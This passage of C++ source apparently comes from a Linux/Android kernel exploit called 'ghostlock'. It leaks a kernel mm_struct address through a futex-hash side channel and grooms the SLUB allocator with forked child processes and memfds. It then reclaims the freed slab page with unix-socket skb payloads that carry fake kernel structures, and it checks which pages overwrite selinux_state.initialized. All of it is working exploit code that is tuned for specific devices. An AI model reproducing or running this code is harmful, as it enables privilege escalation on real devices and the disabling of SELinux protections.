        for (size_t i = 0; i < spray_ctx.childs.size(); i++) {
            spray_ctx.childs[i] = clone_child();
            spray_ctx.memfds[i] = open_memfd(spray_ctx.childs[i]);
        }

        int32_t cpu_count = static_cast<int32_t>(sysconf(_SC_NPROCESSORS_ONLN));
        kernelsnitch::KernelSnitchOwner snitch = kernelsnitch::KernelSnitchOwner::create(
            session::g_exploit_session.profile.mm_struct_stride(kernel::MM_STRUCT_SZ),
            kernel::MM_ORDER, static_cast<size_t>(cpu_count), ghostlock::profile::kernelsnitch_collisions(), 0,
            static_cast<size_t>(config::runtime_config_snapshot().main_cpu),
            /* TFY-LX3 port: vendor-patched futex table size (profile override) */
            ghostlock::profile::futex_hash_table_size(),
            /* TFY-LX3 port: vendor futex hash base adjustment (profile override) */
            ghostlock::profile::futex_hash_initval_adjust(),
            /* TFY-LX3 port: skip the tag-sweep leak pass (poison on this
             * device; profile override, default keeps upstream) */
            ghostlock::profile::kernelsnitch_leak_tag_sweep());
        /* The forked leak child borrows the shared mmap context through this
         * compatibility alias; the owner remains the only releaser. */
        auto clear_snitch_alias =
                make_scope_exit([]() noexcept { ks = nullptr; });
        ks = snitch.get();
        pr_info("[spray] mm spray + kernelsnitch ready (cpu=%d) +%lldms\n",
                cpu_count, ms_since(&t_spray));

        for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
            pre_ctx.childs[i] = clone_child();
        }
        child_leak = ChildProcess(clone_leak_child());
        for (size_t i = 0; i < post_ctx.childs.size(); i++) {
            post_ctx.childs[i] = clone_child();
        }

        for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
            pre_ctx.memfds[i] = open_memfd(pre_ctx.childs[i]);
        }
        session::g_exploit_session.heap.leak_memfd.reset(open_memfd(child_leak.get()));
        for (size_t i = 0; i < post_ctx.childs.size(); i++) {
            post_ctx.memfds[i] = open_memfd(post_ctx.childs[i]);
        }

        for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
            kill_child(pre_ctx.childs[i]);
        }
        for (size_t i = 0; i < post_ctx.childs.size(); i++) {
            kill_child(post_ctx.childs[i]);
        }
        for (size_t i = 0; i < spray_ctx.childs.size(); i++) {
            kill_child(spray_ctx.childs[i]);
        }
        pr_info("[spray] finding futex collisions... +%lldms\n",
                ms_since(&t_spray));
        {
            struct timespec t_wait;
            clock_gettime(CLOCK_MONOTONIC, &t_wait);
            const pid_t leak_pid = child_leak.get();
            int32_t leak_status = 0;
            pid_t wp = 0;
            long long last_beat = 0;
            for (;;) {
                wp = waitpid(leak_pid, &leak_status, WNOHANG);
                if (wp == leak_pid) {
                    child_leak.mark_reaped();
                    break;
                }
                if (wp < 0) {
                    pr_warning("waitpid leak child: %m\n");
                    child_leak.mark_reaped();
                    break;
                }
                long long waited = ms_since(&t_wait);
                uint32_t timeout_ms =
                        session::g_exploit_session.profile.execution()
                        ->heap_kernelsnitch_timeout_ms;
                if (static_cast<uint64_t>(waited) >= timeout_ms) {
                    pr_warning("leak child stuck >%ums, killing it\n", timeout_ms);
                    (void) child_leak.terminate_and_wait(SIGKILL);
                    break;
                }
                if (waited - last_beat >= 2000) {
                    size_t scan_done = ks->scan_done;
                    size_t scan_total = ks->total_futexes;
                    if (scan_done > scan_total) scan_done = scan_total;
                    size_t scan_id = (scan_done * 4096) | ((scan_done * 8) % 4096);
                    if (scan_id > static_cast<size_t>FUTEX_SZ) scan_id = static_cast<size_t>FUTEX_SZ;
                    pr_info("[spray]   still finding collisions (%llds) %zu%% "
                            "(futex 0x%zx/0x%zx)...\n",
                            waited / 1000,
                            scan_total ? scan_done * 100 / scan_total : 0,
                            scan_id, (size_t) FUTEX_SZ);
                    last_beat = waited;
                }
                usleep(50000);
            }
            if (wp == leak_pid &&
                (!WIFEXITED(leak_status) || WEXITSTATUS(leak_status) != 0)) {
                pr_warning("leak child exit status=%d\n", leak_status);
            }
        }
        if (!snitch.has_collisions()) {
            pr_warning("[spray] futex collisions not found\n");
            snitch.reset();
            for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                kill_child(prepare_ctx.childs[i]);
            }
            cleanup_page_prepare_state();
            return 0;
        }

        pr_info("[spray] futex collisions found +%lldms\n",
                ms_since(&t_spray));
        (void) snitch.scan();
        pr_info("[spray] mm_struct leaked=0x%zx +%lldms\n",
                snitch.result(), ms_since(&t_spray));
        uintptr_t leaked = snitch.result();
        /* the tag nibble replaces bits 56-59; 0xf restores the canonical VA */
        leaked |= static_cast<uintptr_t>(0xf) << 56;
        (session::g_exploit_session.heap.current.last_mm_struct) = leaked;
        /* mm_structs live in the direct map */
        if (leaked == static_cast<uintptr_t>(-1) ||
            leaked < kernel::KERNELSNITCH_IDENTITY_START ||
            leaked >= kernel::g_direct_map_end) {
            pr_warning("KernelSnitch mm_struct leak failed\n");
            snitch.reset();
            for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                kill_child(prepare_ctx.childs[i]);
            }
            cleanup_page_prepare_state();
            return 0;
        }
        /* The side channel can report an address that is not a real mm of this
         * boot's linear map (annotated false positive: boot#14 p<0, boot#21
         * p≈−27GB — both passed the window check above and poisoned the gate).
         * Invert the alias with the profile's own X and require a plausible
         * DRAM physical page; anything else burns an attempt instead of the
         * gate (data/mm-leak-dram-guard-plan.md). */
        const auto mm_phys =
                session::g_exploit_session.addresses.linear_map_phys_checked(leaked);
        if (!mm_phys || mm_phys->value() >= (uintptr_t{1} << 33)) {
            pr_warning("KernelSnitch mm_struct leak out of DRAM: VA=0x%zx p=%llx\n",
                       static_cast<size_t>(leaked),
                       mm_phys ? static_cast<long long>(mm_phys->value()) : -1LL);
            snitch.reset();
            for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                kill_child(prepare_ctx.childs[i]);
            }
            cleanup_page_prepare_state();
            return 0;
        }

        uintptr_t base = leaked & ~(kernel::ORDER3_SIZE - 1);
        if (!prepare_skb_payload(base, request)) {
            snitch.reset();
            for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
                kill_child(prepare_ctx.childs[i]);
            }
            cleanup_page_prepare_state();
            return 0;
        }

        SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, reclaim_sv.data()));
        session::g_exploit_session.heap.current.state = memory::PayloadPageState::Current;
        int32_t sndbuf = 1 << 20;
        setsockopt(reclaim_sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
        int32_t reclaim_flags = fcntl(reclaim_sv[0], F_GETFL, 0);
        if (reclaim_flags >= 0) {
            fcntl(reclaim_sv[0], F_SETFL, reclaim_flags | O_NONBLOCK);
        }
        std::array<int32_t, 2> pcp_shaping_sv{};
        SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, pcp_shaping_sv.data()));
        /* Same reason as reclaim_sv: unix_stream_sendmsg caps each skb at
         * sndbuf>>1 - 64 before the 0x8EC0 cap; a small wmem_default would
         * shrink the send below PAYLOAD_SEND_LEN and drop the order-3 frag
         * (data/payload-sendlen-0x8e80-plan.md). */
        int32_t shaping_sndbuf = 1 << 20;
        setsockopt(pcp_shaping_sv[0], SOL_SOCKET, SO_SNDBUF, &shaping_sndbuf,
                   sizeof(shaping_sndbuf));

        struct iovec iov{};
        iov.iov_base = skb_buf();
        /* Order-3 skb: the payload must recycle the freed mm_struct slab page
         * for fake_lock/fake_task to be readable by the PI walk (see
         * constants.hpp PAYLOAD_SEND_LEN). */
        iov.iov_len = kernel::PAYLOAD_SEND_LEN;

        struct msghdr msg{};
        msg.msg_iov = &iov;
        msg.msg_iovlen = 1;

        SYSCHK(sendmsg(pcp_shaping_sv[0], &msg, 0));

        kernel::pin_to_core(static_cast<size_t>(config::runtime_config_snapshot().main_cpu));
        sched_yield();
        sched_yield();
        sched_yield();
        sched_yield();
        /* SLUB cpu-partial: Design H v2 (data/landing-probe-plan.md; the Design
         * G mid-sequence flush model was falsified by the re-trace
         * data/p-lifecycle-retrace-b3.md: the leak page pushed frozen by its
         * first close never reaches the buddy from the was_frozen path
         * (slub.c:2873-2882), and a mid-sequence flush leaves it exposed on the
         * shared node partial list for the rest of the close sequence — long
         * enough for a foreign get_partial_node walk (slub.c:1807-1848) to rip
         * and re-freeze it elsewhere (put_cpu_partial drain=0, no flush check).
         * Here, BEFORE the closes, the leak page is still IV-full (full+
         * unfrozen, on no list) — invisible to pops and allocations — so the
         * fork bursts below cannot touch it. The churn is kept small only to
         * refresh the buddy and exercise the burst pattern: 8 blocks exhaust in
         * the first ~9 close steps, collapsing phase I from seconds to ~ms so P
         * is never exposed mid-sequence. The deterministic parking happens in
         * the witness flush right before the leak close: see the kill loop
         * below. Close order and send position below are untouched; only
         * kill_child calls are interleaved. */
        std::vector<pid_t> churn;
        churn.reserve(static_cast<size_t>(kernel::CHURN_BLOCKS) * mm_objs_per_slab);
        for (size_t i = 0;
             i < static_cast<size_t>(kernel::CHURN_BLOCKS) * mm_objs_per_slab;
             i++) {
            churn.push_back(clone_child());
        }
        pr_info("[spray] churn forked %zu children +%lldms\n", churn.size(),
                ms_since(&t_spray));
        /* Design H witness blocks: fresh IV-full pages forked after the churn
         * ones, kept OUT of the burst stream (their own vector) so they are
         * still full when the pre-leak-close flush needs them. Their first 2
         * children provide the pushes that cross s->cpu_partial = 13; the rest
         * are reaped after the reclaim sends (same ownership pattern as the
         * churn: PDEATHSIG, vector-local pids, all reaped before return). */
        std::vector<pid_t> witness;
        witness.reserve(static_cast<size_t>(kernel::WITNESS_PAGES) * mm_objs_per_slab);
        for (size_t i = 0;
             i < static_cast<size_t>(kernel::WITNESS_PAGES) * mm_objs_per_slab;
             i++) {
            witness.push_back(clone_child());
        }
        pr_info("[spray] witness forked %zu children +%lldms\n", witness.size(),
                ms_since(&t_spray));
        size_t churn_next = 0;
        auto churn_exit_burst = [&]() {
            for (size_t n = 0;
                 n < kernel::CHURN_EXITS_PER_CLOSE && churn_next < churn.size();
                 n++) {
                kill_child(churn[churn_next]);
                churn[churn_next] = 0;
                churn_next++;
            }
        };
        for (size_t i = 0; i < pre_ctx.childs.size(); i++) {
            SYSCHK(close(pre_ctx.memfds[i]));
            pre_ctx.memfds[i] = -1;
            churn_exit_burst();
        }
        /* Close EVERY post memfd: the leak page only recycles (order-3 buddy
         * LIFO into the payload frag) when all 34 objects are unreferenced.
         * The old "keep the last post memfd pinned" left that mm on the LEAK
         * page whenever the leak slot < mm_objs_per_slab-1 (run 8: slot #3 ⇒
         * last post = slot #33 on-page ⇒ page pinned forever ⇒ walk hangs on
         * stale content). Nothing reads it during the route; the next
         * prepare's cleanup_page_prepare_state released it anyway.
         * data/mm-leak-dram-guard-plan.md. */
        for (size_t i = 0; i < post_ctx.childs.size(); i++) {
            SYSCHK(close(post_ctx.memfds[i]));
            post_ctx.memfds[i] = -1;
            churn_exit_burst();
        }
        for (size_t i = 0; i < spray_ctx.childs.size(); i += mm_objs_per_slab) {
            SYSCHK(close(spray_ctx.memfds[i]));
            spray_ctx.memfds[i] = -1;
            churn_exit_burst();
        }

        SYSCHK(close(pcp_shaping_sv[0]));
        churn_exit_burst();
        SYSCHK(close(pcp_shaping_sv[1]));
        churn_exit_burst();
        sched_yield();
        sched_yield();
        sched_yield();
        sched_yield();
        /* Design H witness flush (data/landing-probe-plan.md §3, re-trace b3
         * §4): kill the first 2 children of each witness block — fresh IV-full
         * pages — right before the leak close. Each first-free freezes its page
         * and pushes it with put_cpu_partial(drain=1) (+1 to the accumulated
         * pobjects counter, computed at push time); 48 kills give >= 14
         * effective pushes (the 2nd child per block covers a foreign fork
         * straddling the page boundary), so the counter crosses
         * s->cpu_partial = 13 within the burst and unfreeze_partials parks the
         * whole cpu-partial list on the node partial list: P (inuse = 1 — the
         * leak memfd still holds it, so P is never empty before the close
         * below) leaves the list UNFROZEN, and every witness page (inuse = 32)
         * parks beside it, satisfying nr_partial >= min_partial = 5 for the
         * slab_empty synchronous discard. The exposure window from the flush to
         * the leak close is bounded by the remaining kills (~ms) — too short
         * for a foreign get_partial_node rip. MUST stay before the leak close:
         * the invariant "leak close -> 4x sendmsg with nothing in between" is
         * what makes P the last order-3 block freed, i.e. the buddy head the
         * reclaim frag takes. */
        for (size_t k = 0; k < kernel::WITNESS_PAGES; k++) {
            for (size_t j = 0; j < 2; j++) {
                const size_t idx =
                        k * mm_objs_per_slab + static_cast<size_t>(j);
                kill_child(witness[idx]);
                witness[idx] = 0;
            }
        }
        pr_info("[spray] witness flush armed +%lldms\n", ms_since(&t_spray));
        /* Reap the snitch child's memfd: closing it is what drops the
         * mm_struct reference the spray depends on (the previous SYSCHK_pr
         * expansion dropped the close call). */
        const int32_t leak_fd = session::g_exploit_session.heap.leak_memfd.release();
        if (close(leak_fd) != 0) {
            pr_error("SYSCHK(close(memfd_leak)): %m\n");
        }
        session::g_exploit_session.heap.leak_memfd.reset();
        for (int32_t i = 0; i < kernel::SKB_RECLAIM_SENDS; i++) {
            errno = 0;
            ssize_t sent = sendmsg(reclaim_sv[0], &msg, MSG_DONTWAIT);
            if (sent <= 0) {
                break;
            }
        }
        /* Churn ownership (data/slub-cpu-partial-churn-plan.md §4.1): with
         * 32 blocks x 34 children = 1088 and 74 close steps x 16 exits = 1184
         * slots this is normally empty — every child was already reaped by the
         * interleaved bursts before the leak close. Kept as the safety net for
         * any geometry drift (mm_objs_per_slab override in a future profile). */
        for (size_t i = churn_next; i < churn.size(); i++) {
            if (churn[i] > 0) {
                kill_child(churn[i]);
            }
        }
        /* Design H: reap the surviving witness children (the last 32 per
         * block). These frees run after the reclaim sends, so they cannot
         * steal the frag; emptying a parked node-partial witness page takes the
         * slab_empty path and merely refreshes the buddy for the next
         * attempt. */
        for (size_t i = 0; i < witness.size(); i++) {
            if (witness[i] > 0) {
                kill_child(witness[i]);
            }
        }
        pr_info("[spray] payload ready +%lldms\n", ms_since(&t_spray));
        snitch.reset();

        for (size_t i = 0; i < prepare_ctx.childs.size(); i++) {
            SYSCHK(close(prepare_ctx.memfds[i]));
            prepare_ctx.memfds[i] = -1;
            kill_child(prepare_ctx.childs[i]);
        }

        return base;
    }

    uintptr_t prepare_good_kernel_page(const memory::WriteRequest &request) {
        uint32_t max_attempts = session::g_exploit_session.profile.heap_prepare_max_attempts();
        struct timespec t_good;
        clock_gettime(CLOCK_MONOTONIC, &t_good);
        struct timespec deadline = t_good;
        uint64_t timeout_ns =
                static_cast<uint64_t>(session::g_exploit_session.profile.heap_prepare_timeout_ms()) * 1000000ULL;
        deadline.tv_sec += static_cast<time_t>(timeout_ns / 1000000000ULL);
        deadline.tv_nsec += static_cast<long>(timeout_ns % 1000000000ULL);
        if (deadline.tv_nsec >= 1000000000L) {
            deadline.tv_sec++;
            deadline.tv_nsec -= 1000000000L;
        }
        for (uint32_t attempt = 1; attempt <= max_attempts; attempt++) {
            uintptr_t base = prepare_kernel_page(&request);
            if (base) {
                memory::PayloadWriteLayout layout = {
                    .parent = (session::g_exploit_session.heap.current.fake_parent),
                    .right = (session::g_exploit_session.heap.current.fake_right),
                    .left = (session::g_exploit_session.heap.current.fake_left),
                    .fops = (session::g_exploit_session.heap.current.fake_fops),
                };
                if (!payload_write_layout_matches_request(&request, &layout)) {
                    pr_warning("payload arm mismatch preserve_child=%d right=%016zx\n",
                               request.preserve_child, layout.right);
                } else if (!payload_write_layout_accepts_page(&request, &layout)) {
                    pr_warning("page %016zx stores an even byte over "
                               "selinux_state.initialized; taking another\n", base);
                } else {
                    pr_info("prepare_kernel_page ok attempt=%u +%lldms\n", attempt,
                            ms_since(&t_good));
                    return base;
                }
            }
            struct timespec now;
            clock_gettime(CLOCK_MONOTONIC, &now);
            if (now.tv_sec > deadline.tv_sec ||
                (now.tv_sec == deadline.tv_sec && now.tv_nsec >= deadline.tv_nsec)) {
                pr_warning("prepare_kernel_page timeout after %u attempts\n", attempt);
                break;
            }
            pr_warning("prepare_kernel_page retry %u/%u +%lldms\n", attempt,
                       max_attempts, ms_since(&t_good));
        }
        return 0;
    }
} // namespace ghostlock::support
